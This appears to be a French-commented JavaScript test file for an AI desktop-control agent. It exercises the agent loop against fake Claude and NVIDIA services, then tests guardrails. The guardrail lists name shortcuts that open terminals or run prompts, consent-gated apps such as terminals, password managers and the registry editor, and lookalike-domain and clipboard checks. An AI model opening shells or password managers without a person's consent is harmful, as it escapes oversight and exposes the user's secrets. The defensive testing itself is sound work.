      /* la même demande par l'IA d'NVIDIA (un service au format OpenAI, sans Claude ; le propriétaire, 19/11/2026 : « je
         n'ai pas encore claude ; tout doit fonctionner avec nvidia ») : les outils du connecteur en fonctions, la lecture
         sans carte, la création refusée jamais appelée, la fin par « terminer » */
      {
        const s7 = D.serveurDistant(spec, opD), d7 = await s7.demarrer(null).catch(e => ({ erreur: e.message }));
        const fo = await fauxOuvert((tour, j) => tour === 0 ? [appelO('o1', 'jira__searchIssues', { jql: 'status = Open' })] : tour === 1 ? [appelO('o2', 'jira__createIssue', { project: 'BLUE', summary: 'Bug d\'export' })] : [appelO('o3', 'terminer', { resume: 'Vous avez deux tickets ouverts.' })]);
        const demandes7 = [], appels7 = fd.etat.appels.length; let r7 = null;
        try { r7 = await P.piloter({ tache: 'Dans Jira, quels sont mes tickets ouverts ?', ouvert: { url: fo.url, cle: 'nvapi-essai', modele: 'nvidia/essai', nom: 'NVIDIA' }, sansEcran: true, ecran: null, progres: () => {}, mcp: d7.outils ? [{ spec: spec, outils: d7.outils, sorte: s7.sorte, appeler: (o, a, sg) => s7.appeler(o, a, sg) }] : [],
          accord: async (a, d) => { demandes7.push([a, d]); return false; } }); } catch (e) { r7 = { fin: 'exception', texte: e.message }; }
        s7.arreter(); fo.fermer();
        const q0 = (fo.requetes[0] || {}).corps || {}, fns = (q0.tools || []).map(x => x.function && x.function.name), toolMsg = id => { for (const q of fo.requetes) for (const m of (q.corps.messages || [])) if (m.role === 'tool' && m.tool_call_id === id) return m.content; return ''; };
        chk(r7 && r7.fin === 'fait' && r7.texte === 'Vous avez deux tickets ouverts.' && r7.captures === 0 && fo.requetes.length === 3 && (fo.requetes[0] || {}).cle === 'Bearer nvapi-essai' && q0.model === 'nvidia/essai'
          && fns.includes('jira__searchIssues') && fns.includes('terminer') && !fns.includes('cliquer') && !/image_url/.test(JSON.stringify(q0.messages)) && /La demande : Dans Jira/.test(JSON.stringify(q0.messages))
          && /BLUE-15/.test(toolMsg('o1')) && /refusé cet appel/.test(toolMsg('o2')) && fd.etat.appels.slice(appels7).map(x => x.outil).join() === 'searchIssues' && demandes7.length === 1 && /Créer un ticket/.test(demandes7[0][0]),
          'sans Claude, par l\'IA d\'NVIDIA (le format OpenAI) : les seuls outils du connecteur en fonctions, la demande en texte, la clé en Bearer ; la lecture passe, la création attend l\'accord, refusée elle n\'est jamais appelée ; « terminer » finit', { r7, fns, n: fo.requetes.length, appels: fd.etat.appels.slice(appels7).map(x => x.outil), demandes7 });
      }
      await fd.fermer();
    }
  }
  console.log('═══ LE PILOTAGE PAR L\'IA D\'NVIDIA, SANS CLAUDE (dans Node seul)');
  {
    /* la boucle au format OpenAI de pilote.cjs, sur un faux écran (1280 × 800) et un faux service : le modèle vise sur une
       grille de 0 à 1000, que Blue ramène aux pixels de la capture ; la garde tient comme pour Claude (une adresse absente
       de la tâche attend l'accord, refusée elle n'est pas tapée, ni la suite du tour) ; après un tour qui agit, une
       capture neuve part, et seule la dernière reste en image dans la conversation ; « terminer » finit */
    let P = null; try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
    const joue = [], accords = [];
    const ecranO = { capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }), agir: async (nom, e) => { joue.push(nom + ' ' + JSON.stringify(e)); return { texte: 'OK' }; } };
    const fo = await fauxOuvert(tour => tour === 0 ? [appelO('c1', 'cliquer', { x: 500, y: 500 }), appelO('c2', 'taper', { texte: 'Bonjour' })]
      : tour === 1 ? [appelO('c3', 'taper', { texte: 'voir www.ailleurs.exemple' }), appelO('c4', 'touches', { touches: 'ctrl+s' })]
        : tour === 2 ? [appelO('c5', 'touches', { touches: 'ctrl+s' }), appelO('c6', 'defiler', { x: 1000, y: 0, sens: 'bas' })] : [appelO('c7', 'terminer', { resume: 'J\'ai écrit Bonjour et enregistré.' })]);
    let rO = null;
    try { rO = P ? await P.piloter({ tache: 'écris Bonjour dans le Bloc-notes et enregistre', ouvert: { url: fo.url, cle: 'nvapi-essai', modele: 'nvidia/nemotron-essai', nom: 'NVIDIA' }, ecran: ecranO, plateforme: 'linux', progres: () => {}, accord: async a => { accords.push(a); return false; } }) : null; } catch (e) { rO = { fin: 'exception', texte: e.message }; }
    fo.fermer();
    const q0 = (fo.requetes[0] || {}).corps || {}, dernier = (fo.requetes[fo.requetes.length - 1] || {}).corps || {}, fns = (q0.tools || []).map(x => x.function && x.function.name);
    const images = (dernier.messages || []).filter(m => Array.isArray(m.content) && m.content.some(b => b.type === 'image_url')).length;
    chk(rO && rO.fin === 'fait' && rO.texte === 'J\'ai écrit Bonjour et enregistré.' && JSON.stringify(joue) === JSON.stringify(['left_click {"coordinate":[640,400]}', 'type {"text":"Bonjour"}', 'key {"text":"ctrl+s"}', 'scroll {"coordinate":[1279,0],"scroll_direction":"down","scroll_amount":3}'])
      && accords.length === 1 && /ailleurs\.exemple/.test(accords[0]) && JSON.stringify(rO.fait) === JSON.stringify(['clique', 'tape « Bonjour »', 'appuie sur Ctrl+S', 'fait défiler'])
      && (fo.requetes[0] || {}).cle === 'Bearer nvapi-essai' && ['cliquer', 'taper', 'touches', 'defiler', 'glisser', 'attendre', 'capture_ecran', 'demander_accord', 'terminer'].every(n => fns.includes(n))
      && (q0.messages || [])[1] && Array.isArray(q0.messages[1].content) && q0.messages[1].content.some(b => b.type === 'image_url' && /^data:image\/jpeg;base64,/.test(b.image_url.url)) && images === 1 && rO.captures === 3,
      'sans Claude, par l\'IA d\'NVIDIA (le format OpenAI) : la grille de 0 à 1000 ramenée aux pixels de la capture (500,500 → 640,400 ; 1000,0 → le coin) ; une adresse absente de la tâche attend l\'accord, refusée elle n\'est pas tapée, ni la suite du tour ; une capture neuve après chaque tour qui agit, la dernière seule en image ; « terminer » finit', { rO, joue, accords, fns, images, n: fo.requetes.length });
  }
  console.log('═══ LE PILOTAGE ÉCONOME : LE CACHE ET LE COMPTE (dans Node seul)');
  {
    /* la boucle du pilotage (bureau/pilote.cjs), sur un faux écran (des captures et des actions, rien n'est touché) et
       le faux service de Claude, pris pour l'API de Claude elle-même : sans adresse, le SDK suit ANTHROPIC_BASE_URL */
    let P = null; try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
    const joue = [];
    const ecranFaux = { capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }), agir: async (nom, e) => { joue.push(nom); return /^(screenshot|zoom)$/.test(nom) ? { image: { media: 'image/jpeg', data: '/9j/BBBB' } } : { texte: 'OK' }; } };
    const tacheNode = async (budget, scenario) => {
      const n0 = claude.requetes.length; claude.scenario = scenario;
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let res = null;
      try { res = await P.piloter({ tache: 'essai du compte', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', effort: 'medium', budget: budget, ecran: ecranFaux, progres: () => {}, accord: async () => true }); } catch (e) { res = { fin: 'exception', texte: String(e && e.message || e) }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      return { res: res, rq: claude.requetes.slice(n0) };
    };
    if (!P) chk(false, 'le pilotage (bureau/pilote.cjs) se charge');
    else {
      /* trois tours : une capture et un clic, puis un zoom et une frappe, puis la fin ; un budget trop petit (5 000) */
      const a = await tacheNode(5000, tour => tour === 0 ? [action('c1', 'screenshot'), action('c2', 'left_click', { coordinate: [10, 10] })]
        : tour === 1 ? [action('c3', 'zoom', { region: [0, 0, 200, 100] }), action('c4', 'type', { text: 'ok' })] : [{ type: 'text', text: 'Fini.' }]);
      const j = a.res.jetons || {}, budgets = a.rq.map(q => JSON.stringify((q.corps.output_config || {}).task_budget));
      chk(a.rq.length === 3 && a.rq.every(q => cacheDemande(q.corps)),
        'le cache est demandé à chaque tour : le point de la requête, qui avance avec la conversation, et celui du prompt système', a.rq.map(q => ({ requete: q.corps.cache_control, systeme: Array.isArray(q.corps.system) ? q.corps.system.map(s => s.cache_control) : typeof q.corps.system })));
      chk(a.res.fin === 'fait' && a.res.actions === 4 && a.res.captures === 3 && joue.join() === 'screenshot,left_click,zoom,type'
        && j.entree === 4500 && j.ecriture === 9000 && j.lecture === 180000 && j.sortie === 1200,
        'les jetons de chaque tour sont additionnés (entrée, écriture et lecture du cache, sortie), et les captures parties vers Claude comptées : la première, celle du screenshot, celle du zoom', { fin: a.res.fin, actions: a.res.actions, captures: a.res.captures, jetons: a.res.jetons, joue });
      chk(a.rq.every(q => q.beta.split(',').includes('server-side-fallback-2026-07-01') && q.beta.split(',').includes('task-budgets-2026-03-13') && q.corps.fallbacks === 'default' && (q.corps.output_config || {}).effort === 'medium')
        && budgets.every(b => b === JSON.stringify({ type: 'tokens', total: 20000 })),
        'sur l\'API de Claude, pilote.budget devient le budget de la tâche, le même à chaque tour, avec sa bêta (20 000 jetons au moins : 5 000 comptent pour 20 000)', { betas: a.rq.map(q => q.beta), budgets });
      /* sans budget : ni sa bêta ni task_budget, seulement le repli d'un refus */
      const b = await tacheNode(0, () => [{ type: 'text', text: 'Fini.' }]), q0 = b.rq[0] || { corps: {}, beta: '' };
      chk(b.rq.length === 1 && cacheDemande(q0.corps) && q0.beta === 'server-side-fallback-2026-07-01' && !(q0.corps.output_config || {}).task_budget && b.res.captures === 1 && !b.res.actions,
        'sans budget dans les réglages : ni sa bêta ni task_budget ; le cache, toujours', { beta: q0.beta, sortie: q0.corps.output_config, captures: b.res.captures });
      /* le prix : seulement si les réglages le donnent, par million de jetons ; la lecture et l'écriture du cache, d'après l'entrée si elles manquent */
      const px = typeof P.prixDe === 'function' && typeof P.cout === 'function' ? [P.cout(j, P.prixDe({ entree: 4, sortie: 20, lecture: 0.2, ecriture: 5 })), P.prixDe({ entree: 4, sortie: 20 }), P.prixDe({ entree: 4 }), P.prixDe(null), P.prixDe({ entree: 'beaucoup', sortie: 20 }), P.prixDe({ entree: 4, sortie: 20, devise: '€' })] : [];
      chk(px.length === 6 && px[0] && Math.abs(px[0].montant - 0.123) < 1e-9 && px[0].devise === '$' && px[1] && px[1].lecture === 0.4 && px[1].ecriture === 5 && px[2] === null && px[3] === null && px[4] === null && px[5] && px[5].devise === '€',
        'le prix d\'une tâche, seulement si pilote.prix le donne (l\'entrée et la sortie au moins, par million de jetons)', px);
      /* une tâche arrêtée à sa limite (40 tours) rend sa conversation (suite) et ses gestes (fait) ; la reprise continue la
         même conversation, une capture neuve et la consigne de continuer ajoutées aux derniers résultats */
      const c = await tacheNode(0, tour => [action('l' + tour, 'left_click', { coordinate: [5, 5] })]);
      const suite = c.res.suite, nSuite = Array.isArray(suite) ? suite.length : 0, n0 = claude.requetes.length;
      claude.scenario = () => [{ type: 'text', text: 'Fini pour de bon.' }];
      /* vers le faux Claude, comme chaque tâche ici (tacheNode retire l'adresse à la fin de la sienne) */
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      let d = null; try { d = await P.piloter({ tache: 'essai du compte', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', effort: 'medium', budget: 0, ecran: ecranFaux, progres: () => {}, accord: async () => true, reprise: suite }); } catch (e) { d = { fin: 'exception : ' + e.message }; } finally { delete process.env.ANTHROPIC_BASE_URL; claude.scenario = null; }
      const rqD = claude.requetes.slice(n0), msgs = rqD[0] ? rqD[0].corps.messages : [], der = msgs[msgs.length - 1] || { content: [] };
      chk(c.res.fin === 'limite' && nSuite > 40 && (c.res.fait || []).length === 40 && c.res.fait.every(x => x === 'clique') && d.fin === 'fait' && rqD.length === 1 && msgs.length === nSuite
        && der.role === 'user' && der.content.some(b => b.type === 'tool_result') && der.content.some(b => b.type === 'image') && der.content.some(b => b.type === 'text' && /continuer la même tâche/.test(b.text)),
        'une tâche arrêtée à sa limite de tours rend sa conversation et ses gestes ; la reprise continue la même conversation, une capture neuve et la consigne de continuer ajoutées aux derniers résultats', { fin: c.res.fin, nSuite, fait: (c.res.fait || []).length, d: d.fin, n: rqD.length, msgs: msgs.length });
    }
    /* les requêtes de l'application, plus bas, se comptent depuis zéro */
    claude.requetes.length = 0;
  }
  console.log('═══ LE PILOTAGE MESURÉ : LE TEMPS DE CHAQUE PHASE (dans Node seul, 08/12/2026)');
  {
    /* (le lot 3 du plan fusionné : mesurer avant d'optimiser) chaque tâche rend le temps de chacune de ses phases, sur une
       horloge monotone. Un faux écran lent à dessein (la capture 30 ms, un geste 20 ms, l'application visée 10 ms), le faux
       service de Claude, puis celui au format OpenAI ; une carte que la personne met 150 ms à accepter, comptée à part.
       Rien que des durées et des nombres : ni la tâche, ni une image */
    let P = null; try { P = require(path.join(__dirname, '..', 'bureau', 'pilote.cjs')); } catch (e) { }
    const lent = ms => new Promise(r => setTimeout(r, ms));
    const ecranLent = {
      capturer: async () => { await lent(30); return { media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }; },
      agir: async nom => { await lent(nom === 'screenshot' ? 30 : 20); return nom === 'screenshot' ? { image: { media: 'image/jpeg', data: '/9j/BBBB' } } : { texte: 'OK' }; },
      destinataires: async () => { await lent(10); return []; },
      empreinte: async () => { await lent(5); return 'pareil'; },
      versEcran: c => ({ x: c[0], y: c[1] })
    };
    const accordLent = async () => { await lent(150); return true; };
    const auMoins = (a, b) => typeof a === 'number' && a >= b;
    const coherent = ph => Object.keys(ph).every(k => ph[k].n > 0 && ph[k].p50 <= ph[k].p95 && ph[k].p95 <= ph[k].max && ph[k].total >= ph[k].max - 1);
    if (!P) chk(false, 'le pilotage (bureau/pilote.cjs) se charge');
    else {
      process.env.ANTHROPIC_BASE_URL = 'http://127.0.0.1:' + fauxClaude.address().port;
      claude.scenario = tour => tour === 0 ? [action('m1', 'left_click', { coordinate: [10, 10] }), action('m2', 'type', { text: 'ok' })]
        : tour === 1 ? [{ type: 'tool_use', id: 'toolu_m3', name: 'demander_accord', input: { action: 'enregistrer' } }, action('m4', 'screenshot')]
        : [{ type: 'text', text: 'Fini.' }];
      let a = null; try { a = await P.piloter({ tache: 'essai de la mesure', cle: 'cle-essai', url: '', modele: 'claude-opus-5-5', effort: 'medium', budget: 0, ecran: ecranLent, progres: () => {}, accord: accordLent }); } catch (e) { a = { fin: 'exception', texte: String(e && e.message || e) }; }
      claude.scenario = null;
      const t = (a && a.temps) || {}, ph = t.phases || {}, somme = ['modele', 'capture', 'geste', 'cible', 'pose', 'accord'].reduce((x, k) => x + (ph[k] ? ph[k].total : 0), 0);
      chk(a.fin === 'fait' && ph.modele && ph.modele.n === 3 && ph.capture && ph.capture.n === 2 && auMoins(ph.capture.p50, 29) && ph.geste && ph.geste.n === 2 && auMoins(ph.geste.p50, 19)
        && ph.cible && ph.cible.n === 2 && auMoins(ph.cible.p50, 9) && ph.pose && ph.pose.n === 1 && auMoins(ph.pose.p50, 300) && ph.accord && ph.accord.n === 1 && auMoins(ph.accord.p50, 149)
        && auMoins(t.tache, somme - 5) && t.sansAccord <= t.tache - 145 && auMoins(t.premierGeste, 1) && t.premierGeste < t.tache && coherent(ph)
        && !/essai de la mesure|9j/.test(JSON.stringify(t)),
        'chaque tâche rend le temps de ses phases (le lot 3) : trois appels au modèle, deux captures, deux gestes et l\'application qu\'ils visent, l\'écran qui se pose avant de regarder, la carte comptée à part ; médiane, 95e centile, le premier geste ; ni la tâche ni une image', { fin: a.fin, temps: t });
      /* la boucle au format OpenAI (NVIDIA, Gemini) : les mêmes phases */
      const foT = await fauxOuvert(tour => tour === 0 ? [appelO('o1', 'cliquer', { x: 500, y: 500 })] : [appelO('o2', 'terminer', { resume: 'Fait.' })]);
      let b = null; try { b = await P.piloter({ tache: 'essai de la mesure', ouvert: { url: foT.url, cle: 'nvapi-essai', modele: 'nvidia/essai', nom: 'NVIDIA' }, ecran: ecranLent, plateforme: 'win32', progres: () => {}, accord: accordLent }); } catch (e) { b = { fin: 'exception', texte: String(e && e.message || e) }; }
      foT.fermer();
      const tb = (b && b.temps) || {}, pb = tb.phases || {};
      chk(b.fin === 'fait' && pb.modele && pb.modele.n === 2 && pb.capture && pb.capture.n === 2 && pb.geste && pb.geste.n === 1 && pb.cible && pb.cible.n === 1 && pb.pose && pb.pose.n === 1 && !pb.accord
        && auMoins(tb.premierGeste, 1) && tb.sansAccord === tb.tache && coherent(pb),
        'sans Claude, au format OpenAI : les mêmes phases (deux appels, la capture du début et celle d\'après le clic, l\'écran posé entre les deux)', { fin: b.fin, texte: b.texte, temps: tb });
      /* le processus d'aide du pilotage : le temps qu'il met à être prêt, mesuré (il ne capture rien ici : « position » lit
         le curseur ; sous Windows, « vue » compile la capture sans la faire) */
      let aideM = null;
      try {
        const E = new (require(path.join(__dirname, '..', 'bureau', 'ecran.cjs')).Ecran)();
        await borneEssai(E.envoyer({ f: 'position' }), 30000);
        if (process.platform === 'win32') { E.chaufferVue(); await borneEssai(E.vueChauffe, 30000); }
        aideM = E.mesures(); E.arreter();
      } catch (e) { aideM = { erreur: String(e && e.message || e) }; }
      chk(aideM && auMoins(aideM.aide, 1) && (process.platform !== 'win32' || auMoins(aideM.vue, aideM.aide)),
        'le processus d\'aide dit le temps qu\'il a mis à être prêt' + (process.platform === 'win32' ? ', puis sa capture (compilée, rien de pris)' : ''), aideM);
      console.log('    (mesuré ici : le processus d\'aide prêt en ' + (aideM && aideM.aide) + ' ms' + (aideM && aideM.vue ? ', sa capture en ' + aideM.vue + ' ms' : '') + ')');
    }
    claude.requetes.length = 0;
  }
  console.log('═══ LES GARDE-FOUS DU PILOTAGE (dans Node seul)');
  {
    let G = null; try { G = require(path.join(__dirname, '..', 'bureau', 'garde.cjs')); } catch (e) { }
    if (!G) chk(false, 'les garde-fous du pilotage (bureau/garde.cjs) se chargent');
    else {
      /* les raccourcis qui ouvrent une invite ou un terminal : une liste fermée par système, sous les noms que Claude
         emploie (ceux d'ecran.cjs), tenus aussi par hold_key ; ni un autre raccourci, ni celui d'un autre système */
      const carteDe = (pf, nom, e) => { const v = G.nouvelleGarde({ tache: 'une tâche', plateforme: pf }).examiner(nom, e); return v.demande ? v.demande.action : ''; };
      const tenus = [['win32', 'key', 'super+r', /^ouvrir la fenêtre Exécuter de Windows \(Windows\+R\)/], ['win32', 'key', 'Win+R', /Exécuter/], ['win32', 'key', 'windows+shift+r', /Exécuter/], ['win32', 'key', 'Super_L+x', /^ouvrir le menu Windows\+X/], ['win32', 'hold_key', 'super+r', /Exécuter/],
        ['linux', 'key', 'ctrl+alt+t', /^ouvrir un terminal \(Ctrl\+Alt\+T\)$/], ['linux', 'key', 'Control_L+Alt_L+T', /terminal/], ['linux', 'key', 'alt+F2', /^ouvrir la fenêtre qui lance une commande \(Alt\+F2\)$/], ['linux', 'hold_key', 'alt+f2', /Alt\+F2/],
        ['darwin', 'key', 'cmd+space', /^ouvrir Spotlight \(Cmd\+Espace\)/], ['darwin', 'key', 'command+space', /Spotlight/], ['darwin', 'key', 'super+space', /Spotlight/]];
      const libres = [['win32', 'key', 'ctrl+s'], ['win32', 'key', 'super+e'], ['win32', 'key', 'ctrl+alt+t'], ['win32', 'key', 'r'], ['win32', 'hold_key', 'super'], ['linux', 'key', 'super+r'], ['linux', 'key', 'ctrl+t'], ['linux', 'key', 'F2'],
        ['darwin', 'key', 'cmd+c'], ['darwin', 'key', 'ctrl+space'], ['darwin', 'key', 'space'], ['win32', 'left_click', 'super'], ['linux', 'type', 'ctrl+alt+t']];
      const malTenus = tenus.filter(([pf, nom, t, re]) => !re.test(carteDe(pf, nom, { text: t, duration: 1 }))).map(x => x.slice(0, 3)), malLibres = libres.filter(([pf, nom, t]) => carteDe(pf, nom, { text: t, coordinate: [5, 5] }));
      chk(!malTenus.length && !malLibres.length,
        'un raccourci qui ouvre une invite ou un terminal demande l\'accord : Windows+R et Windows+X sous Windows, Ctrl+Alt+T et Alt+F2 sous Linux, Cmd+Espace sous macOS, sous les noms que Claude emploie ; ni un autre raccourci, ni celui d\'un autre système', { malTenus, malLibres });
      /* les adresses : avec leur protocole, « www. », un domaine courant, un chemin, un port, une adresse IP suivie d'un
         chemin, un courriel, dans l'ordre du texte ; ni un nom de fichier, ni un nombre, ni une abréviation ; l'hôte est
         celui qu'un navigateur ouvrirait ; un nom accentué, et un sosie en cyrillique, sont d'autres sites */
      const vues = G.adresses('Écrivez à Paul.Martin@Exemple.fr ou https://www.exemple.com/a?b=1, voir www.site.org. Le fichier rapport.pdf, notes.txt, notes.md, script.py, 3.14, M. Dupont, p.ex., à 12.30, la section 1.2.3.4 ; ailleurs.ru et 10.20.30.40:8080/x ; café.fr ; ailleurs.zzz/page ; https://exemple.com@autre.fr/ (voir lien.io).').map(x => x.cle);
      const sosie = G.adresses('https://exаmple.com').map(x => x.cle), vrai = G.adresses('https://example.com').map(x => x.cle);
      chk(vues.join() === ['courriel:paul.martin@exemple.fr', 'site:exemple.com', 'site:site.org', 'site:ailleurs.ru', 'site:10.20.30.40', 'site:xn--caf-dma.fr', 'site:ailleurs.zzz', 'site:autre.fr', 'site:lien.io'].join() && sosie.length === 1 && vrai.join() === 'site:example.com' && sosie[0] !== vrai[0],
        'une adresse web ou de courriel est reconnue (protocole, « www. », domaine courant, chemin, port, adresse IP suivie d\'un chemin), sans nom de fichier, nombre ni abréviation ; un nom accentué, ou son sosie en cyrillique, est un site à part', { vues, sosie, vrai });
      /* une tâche : ses adresses ne demandent rien (sans « www. », protocole ni majuscules) ; une autre, un accord par
         adresse et par tâche ; un refus vaut pour la tâche */
      const g = G.nouvelleGarde({ tache: 'Va sur exemple.com et écris à paul@exemple.fr', plateforme: 'linux' }), suite = [];
      const pas = (nom, e, o, oui) => { const v = g.examiner(nom, e || {}, o); suite.push(v.refus ? 'refus' : v.demande ? 'carte' : '-'); if (v.demande) g.repondre(v, oui); if (!v.refus && (!v.demande || oui)) g.jouee(v); return v; };
      pas('type', { text: 'https://www.exemple.com/connexion' }); pas('type', { text: ' PAUL@exemple.fr' }); pas('left_click', { coordinate: [5, 5] });
      const deux = pas('type', { text: 'Écrire à inconnu@ailleurs.fr, voir ailleurs.fr/page' }, null, true);
      pas('type', { text: ' inconnu@ailleurs.fr et ailleurs.fr/autre' }); pas('left_click', {});
      const non = pas('type', { text: 'autre.net' }, null, false), encore = pas('type', { text: 'http://AUTRE.net/x' });
      chk(suite.join() === '-,-,-,carte,-,-,carte,refus' && deux.demande.action === 'taper les adresses « inconnu@ailleurs.fr » et « ailleurs.fr/page », qui ne sont pas dans votre tâche'
        && /^Non jouée : la personne refuse que tu tapes l'adresse « autre\.net », absente de sa tâche\./.test(non.demande.erreur) && /^Non jouée : la personne a déjà refusé l'adresse « http:\/\/AUTRE\.net\/x » dans cette tâche\./.test(encore.refus || ''),
        'les adresses de la tâche ne demandent rien ; une autre, une carte, et un accord par adresse et par tâche ; refusée, elle l\'est pour toute la tâche, sans redemander', { suite, deux: deux.demande, non: non.demande, encore: encore.refus });
      /* (03/12/2026, l'essai du propriétaire : « lance la lecture d'une des vidéos de YouTube », puis « Je peux ouvrir l'adresse
         https://www.youtube.com, qui n'est pas dans votre tâche ? ») un site nommé dans la tâche par son nom ne demande rien ;
         un sous-domaine qui porte ce nom (youtube.exemple.com), si ; un site jamais nommé, si */
      {
        const ouvre = (tache, url) => { const v = G.nouvelleGarde({ tache: tache, plateforme: 'win32' }).ouvrir(url); return v.refus ? 'refus' : v.demande ? 'carte' : '-'; };
        const l = [ouvre('lance la lecture d\'une des vidéos de la file d\'actualité youtube dans votre navigateur', 'https://www.youtube.com'), ouvre('cherche un tuto sur YouTube', 'https://m.youtube.com/watch?v=x'),
          ouvre('cherche la météo sur google', 'https://www.google.co.uk/search?q=x'), ouvre('lance une vidéo sur youtube', 'https://youtube.exemple.com/'), ouvre('lance une vidéo', 'https://www.youtube.com')];
        chk(l.join() === '-,-,-,carte,carte', 'un site que la tâche nomme (« sur YouTube », « google ») s\'ouvre sans carte ; un sous-domaine qui porte ce nom (youtube.exemple.com) et un site jamais nommé en demandent une', { l });
      }
      /* une adresse écrite en morceaux, ou touche par touche, est vue entière, pas à travers un clic ; coller compte comme
         taper (le presse-papiers) ; une adresse lue dans une carte d'accord acceptée est accordée */
      suite.length = 0;
      pas('left_click', {}); pas('type', { text: 'quelque' }); const morceaux = pas('type', { text: '.org/page' }, null, false);
      pas('left_click', {}); pas('type', { text: '.org/page' });
      pas('left_click', {}); pas('type', { text: 'mot' }); pas('key', { text: 'period' }); pas('key', { text: 'f' }); const touche = pas('key', { text: 'r' }, null, false);
      pas('left_click', {}); const colle = pas('key', { text: 'ctrl+v' }, { presse: () => 'un texte collé depuis colle.io' }, false);
      g.apprendre('envoyer le courriel à marie@amis.fr'); pas('left_click', {}); pas('type', { text: 'marie@amis.fr' });
      chk(suite.join() === '-,-,carte,-,-,-,-,-,-,carte,-,carte,-,-' && /« quelque\.org\/page »/.test(morceaux.demande.action) && /« mot\.fr »/.test(touche.demande.action) && /^coller l'adresse « colle\.io », qui n'est pas dans votre tâche$/.test(colle.demande.action),
        'une adresse écrite en morceaux ou touche par touche est vue entière (pas à travers un clic) ; coller compte comme taper ; une adresse lue dans une carte acceptée n\'est plus redemandée', { suite, morceaux: morceaux.demande, touche: touche.demande, colle: colle.demande });
      /* un collage refusé, puis repris : la carte montre à la personne l'adresse du presse-papiers ; l'erreur que reçoit
         Claude dit pourquoi sans la citer (il n'a peut-être jamais vu ce que la personne a copié) */
      const gc = G.nouvelleGarde({ tache: 'remplis le formulaire', plateforme: 'win32' }), copie = () => 'mon code, voir secret-perso.fr/x';
      const c1 = gc.examiner('key', { text: 'ctrl+v' }, { presse: copie }); if (c1.demande) gc.repondre(c1, false);
      const c2 = gc.examiner('key', { text: 'shift+Insert' }, { presse: copie });
      chk(!!c1.demande && /« secret-perso\.fr\/x »/.test(c1.demande.action) && /^Non jouée : la personne refuse que tu colles le presse-papiers, qui contient une adresse absente de sa tâche\./.test(c1.demande.erreur) && !/secret-perso/.test(c1.demande.erreur)
        && !!c2.refus && /presse-papiers/.test(c2.refus) && !/secret-perso/.test(c2.refus),
        'un collage refusé, puis repris : la carte montre à la personne l\'adresse du presse-papiers, l\'erreur que reçoit Claude dit pourquoi sans la citer', { carte: c1.demande && c1.demande.action, erreur: c1.demande && c1.demande.erreur, ensuite: c2.refus });
      /* un raccourci accordé ne l'est que pour cette fois ; refusé, il l'est pour toute la tâche */
      suite.length = 0;
      pas('key', { text: 'alt+F2' }, null, true); pas('key', { text: 'alt+F2' }, null, false); const r3 = pas('key', { text: 'Alt_L+F2' });
      chk(suite.join() === 'carte,carte,refus' && /^Non jouée : la personne a déjà refusé ce raccourci \(Alt\+F2\) dans cette tâche\./.test(r3.refus || ''),
        'un raccourci accordé ne l\'est que pour cette fois ; refusé, il l\'est pour toute la tâche', { suite, r3: r3.refus });
      /* l'application qui recevrait l'action (I37) : le clavier va au premier plan, un geste de la souris au point visé
         (le curseur, sans coordonnée), un glisser à ses deux bouts ; rien à lire pour regarder, attendre ou bouger */
      const ci = typeof G.cibles === 'function' ? G.cibles : null;
      const vuesC = ci ? [ci('type', { text: 'a' }), ci('key', { text: 'Return' }), ci('hold_key', { text: 'shift' }), ci('left_click', { coordinate: [3, 4] }), ci('double_click', {}), ci('scroll', { coordinate: [5, 6], scroll_direction: 'down' }), ci('left_mouse_down', {}), ci('left_click_drag', { start_coordinate: [1, 2], coordinate: [7, 8] })]
        .concat(['screenshot', 'zoom', 'wait', 'mouse_move', 'cursor_position'].map(n => ci(n, { coordinate: [1, 1] }))).map(x => JSON.stringify(x)) : [];
      chk(vuesC.join(' ') === '[{"clavier":true}] [{"clavier":true}] [{"clavier":true}] [{"point":[3,4]}] [{"point":null}] [{"point":[5,6]}] [{"point":null}] [{"point":[1,2]},{"point":[7,8]}] [] [] [] [] []',
        'une action d\'entrée va au premier plan (le clavier) ou sous le point visé (la souris, aux deux bouts d\'un glisser) ; regarder, attendre ou bouger la souris ne demandent rien', vuesC);
      /* une liste fermée par système : les terminaux, les gestionnaires de mots de passe, les réglages du système et
         l'éditeur du registre, sous les noms que lit le processus d'aide (le processus ou la classe de la fenêtre sous
         Windows, WM_CLASS sous Linux, l'identifiant de l'application sous macOS) */
      const carteApp = (pf, a) => { const g = G.nouvelleGarde({ tache: 'une tâche', plateforme: pf }); const v = typeof g.applications === 'function' ? g.applications([a]) : {}; return v.demande ? v.demande.action : v.refus ? 'refus' : ''; };
      const tenuesA = [['win32', { nom: 'WindowsTerminal', classe: 'CASCADIA_HOSTING_WINDOW_CLASS' }, /^agir dans Windows Terminal, un terminal, qui lance des commandes$/], ['win32', { nom: 'cmd', classe: 'ConsoleWindowClass' }, /^agir dans l'invite de commandes, un terminal/],
        ['win32', { nom: 'python', classe: 'ConsoleWindowClass' }, /^agir dans la console de Windows, un terminal/], ['win32', { nom: 'pwsh.exe', classe: '' }, /^agir dans PowerShell, un terminal/], ['win32', { nom: 'KeePassXC', classe: 'Qt5QWindowIcon' }, /^agir dans KeePassXC, un gestionnaire de mots de passe$/],
        ['win32', { nom: 'SystemSettings', classe: 'ApplicationFrameWindow' }, /^agir dans les Paramètres de Windows, où se règle le système$/], ['win32', { nom: 'mmc', classe: 'MMCMainFrame' }, /^agir dans la console de gestion de Windows/], ['win32', { nom: 'regedit', classe: 'RegEdit_RegEdit' }, /^agir dans l'Éditeur du Registre, qui règle Windows en profondeur$/],
        ['linux', { nom: 'gnome-terminal-server', classe: 'Gnome-terminal' }, /^agir dans le Terminal de GNOME, un terminal/], ['linux', { nom: 'konsole', classe: 'konsole' }, /^agir dans Konsole/], ['linux', { nom: 'xterm', classe: 'XTerm' }, /^agir dans xterm, un terminal, qui lance des commandes$/],
